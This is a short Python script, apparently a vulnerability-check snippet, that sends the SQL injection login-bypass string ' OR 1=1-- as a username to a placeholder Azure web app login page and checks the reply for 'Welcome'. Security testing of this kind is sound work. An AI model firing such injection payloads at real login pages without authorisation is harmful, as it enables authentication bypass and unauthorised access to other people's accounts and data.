import requests
url = "https://your-azure-webapp-url/login"
data = {
    "username": "' OR 1=1--",
    "password": "password" }
response = requests.post(url, data=data) 
if "Welcome" in response.text:
    print("Potential SQL injection vulnerability detected!")
else:
    print("No vulnerability detected.")
